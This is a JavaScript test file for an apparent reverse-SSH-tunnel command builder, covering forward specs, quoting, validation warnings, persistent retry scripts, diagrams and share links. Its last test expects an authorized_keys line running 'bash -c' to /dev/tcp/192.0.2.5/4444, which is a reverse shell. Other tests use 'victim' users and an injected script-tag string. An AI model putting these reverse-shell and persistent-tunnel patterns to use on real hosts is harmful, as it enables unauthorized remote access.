import test from 'node:test';
import assert from 'node:assert/strict';

import {
  buildAuthorizedKeysExample,
  buildConnectCommand,
  buildSshHostBlock,
  buildSshInvocation,
  buildSshScript,
  buildSshShareHash,
  checkBindAddress,
  defaultSshState,
  normalizeSshState,
  renderSshDiagram,
  shellQuote,
  sshStateFromQuery,
  validateSsh,
} from '../public/assets/js/ssh.js';

function base(overrides = {}) {
  return normalizeSshState({ ...defaultSshState(), ...overrides });
}

test('default SSH invocation is a tunnel-only reverse forward with a single -R spec', () => {
  const invocation = buildSshInvocation(defaultSshState());
  assert.equal(invocation.args.at(-1), 'operator@relay.example.com');
  assert.equal(invocation.args.includes('-N'), true);
  const remoteIndex = invocation.args.indexOf('-R');
  assert.ok(remoteIndex >= 0);
  assert.equal(invocation.args[remoteIndex + 1], '127.0.0.1:2222:127.0.0.1:22');
  assert.ok(invocation.args.includes('ExitOnForwardFailure=yes'));
  assert.ok(invocation.args.includes('ServerAliveInterval=30'));
  assert.ok(invocation.explanation.some((row) => row.args[0] === '-R'));
  assert.ok(invocation.explanation.some((row) => row.args[0] === '-N'));
  assert.ok(invocation.oneLiner.includes("'-R' '127.0.0.1:2222:127.0.0.1:22'"));
});

test('relay port, identity and options are rendered with POSIX quoting', () => {
  const state = base({
    relay: { host: 'relay.example.com', port: '2200', user: 'roger', identity: "~/.ssh/it's a key" },
    options: { ...defaultSshState().options, compression: true, verbose: true, noShell: false },
  });
  const invocation = buildSshInvocation(state);
  assert.equal(invocation.args[invocation.args.indexOf('-p') + 1], '2200');
  assert.equal(invocation.args[invocation.args.indexOf('-i') + 1], "~/.ssh/it's a key");
  assert.ok(invocation.args.includes('-v'));
  assert.ok(invocation.args.includes('Compression=yes'));
  assert.equal(invocation.args.includes('-N'), false);
  assert.ok(invocation.oneLiner.includes("'~/.ssh/it'\\''s a key'"));
});

test('IPv6 hosts are bracketed in the destination and forward spec', () => {
  const state = base({
    relay: { host: '2001:db8::10', port: '22', user: 'operator', identity: '' },
    remote: { bind: '::1', port: '2222' },
    target: { host: '2001:db8::20', port: '22' },
  });
  const invocation = buildSshInvocation(state);
  assert.equal(invocation.destination, 'operator@[2001:db8::10]');
  assert.equal(invocation.remoteForward, '[::1]:2222:[2001:db8::20]:22');
});

test('Host block uses the documented two-argument RemoteForward form', () => {
  const block = buildSshHostBlock(defaultSshState());
  assert.match(block, /Host reverse-relay/);
  assert.match(block, /HostName relay\.example\.com/);
  assert.match(block, /RemoteForward 127\.0\.0\.1:2222 127\.0\.0\.1:22/);
  assert.match(block, /IdentitiesOnly yes/);
  assert.match(block, /ExitOnForwardFailure yes/);
});

test('connect-back command uses loopback for loopback binds and the relay for wildcards', () => {
  assert.equal(buildConnectCommand(defaultSshState()), "'ssh' '-p' '2222' 'victim@127.0.0.1'");
  const wildcard = base({ remote: { bind: '0.0.0.0', port: '2222' } });
  assert.equal(buildConnectCommand(wildcard), "'ssh' '-p' '2222' 'victim@relay.example.com'");
  const specific = base({ remote: { bind: '192.0.2.50', port: '2222' } });
  assert.equal(buildConnectCommand(specific), "'ssh' '-p' '2222' 'victim@192.0.2.50'");
});

test('destination ports and target-side loopback are not treated as privileged binds', () => {
  const result = validateSsh(defaultSshState());
  assert.equal(result.warnings.some((warning) => warning.includes('below 1024')), false);
  assert.equal(result.warnings.some((warning) => warning.includes('loopback')), false);
  assert.ok(result.findings.some((finding) => finding.title.includes('example')));
  const remotePrivileged = validateSsh(base({ remote: { bind: '127.0.0.1', port: '80' } }));
  assert.ok(remotePrivileged.warnings.some((warning) => warning.includes('below 1024')));
});

test('SSH validation rejects missing relay values and flags exposure', () => {
  const missing = base({ relay: { host: '', port: '22', user: '', identity: '' } });
  const result = validateSsh(missing);
  assert.ok(result.blocking >= 2);
  assert.ok(result.errors.some((error) => error.includes('Relay host')));
  assert.ok(result.errors.some((error) => error.includes('Relay user')));

  const wildcard = base({ remote: { bind: '0.0.0.0', port: '2222' } });
  const wildcardResult = validateSsh(wildcard);
  assert.equal(wildcardResult.blocking, 0);
  assert.ok(wildcardResult.findings.some((finding) => finding.title.includes('exposed')));
  assert.ok(wildcardResult.findings.some((finding) => finding.title.includes('loopback') || finding.title.includes('forward')));
});

test('SSH validation does not invent an insecure host-key default', () => {
  const script = buildSshScript(defaultSshState());
  assert.ok(script.includes('set -eu'));
  assert.ok(script.includes('umask 077'));
  assert.ok(script.includes('ssh'));
  assert.equal(script.includes('StrictHostKeyChecking=no'), false);
  assert.equal(buildSshInvocation(defaultSshState()).oneLiner.includes('StrictHostKeyChecking'), false);
});

test('persistent script contains a loop and a bounded retry variable', () => {
  const state = base({ options: { ...defaultSshState().options, persistent: true } });
  const script = buildSshScript(state);
  assert.match(script, /while :; do/);
  assert.match(script, /REVERSE_SHELL_RETRY_SECONDS/);
  assert.match(script, /trap /);
  assert.match(script, /exit 0/);
});

test('bind address checks treat wildcards as warnings, not silent defaults', () => {
  assert.equal(checkBindAddress('127.0.0.1').warnings.length, 0);
  assert.equal(checkBindAddress('0.0.0.0').warnings.length, 1);
  assert.equal(checkBindAddress('').errors.length, 1);
  assert.equal(checkBindAddress('bad bind').errors.length, 1);
});

test('share links round-trip SSH fields', () => {
  const state = base({
    relay: { host: 'jump.example.com', port: '2200', user: 'relayuser', identity: '~/.ssh/id_ed25519' },
    remote: { bind: '127.0.0.1', port: '9000' },
    target: { host: '127.0.0.1', port: '22' },
    victimUser: 'deploy',
  });
  const hash = buildSshShareHash(state);
  const query = new URLSearchParams(hash.split('?')[1]);
  const restored = sshStateFromQuery(query, defaultSshState());
  assert.equal(restored.relay.host, 'jump.example.com');
  assert.equal(restored.relay.port, '2200');
  assert.equal(restored.relay.user, 'relayuser');
  assert.equal(restored.remote.port, '9000');
  assert.equal(restored.victimUser, 'deploy');
});

test('the diagram renders a figure with escaped target and relay text', () => {
  const diagram = renderSshDiagram(defaultSshState());
  assert.match(diagram, /<figure class="ssh-diagram">/);
  assert.match(diagram, /Reverse SSH tunnel path/);
  assert.match(diagram, /relay\.example\.com/);
  assert.match(diagram, /127\.0\.0\.1:2222/);
  const escaped = renderSshDiagram(base({ relay: { host: 'relay"><script>', port: '22', user: 'u', identity: '' } }));
  assert.equal(escaped.includes('<script>'), false);
});

test('authorized_keys helper is a conceptual example and escapes quotes', () => {
  const line = buildAuthorizedKeysExample('192.0.2.5', '4444');
  assert.ok(line.startsWith('command="bash -c '));
  assert.ok(line.includes('/dev/tcp/192.0.2.5/4444'));
  assert.ok(line.includes('no-pty'));
  assert.ok(line.includes('ssh-ed25519'));
  assert.equal(shellQuote("a'b"), "'a'\\''b'");
});
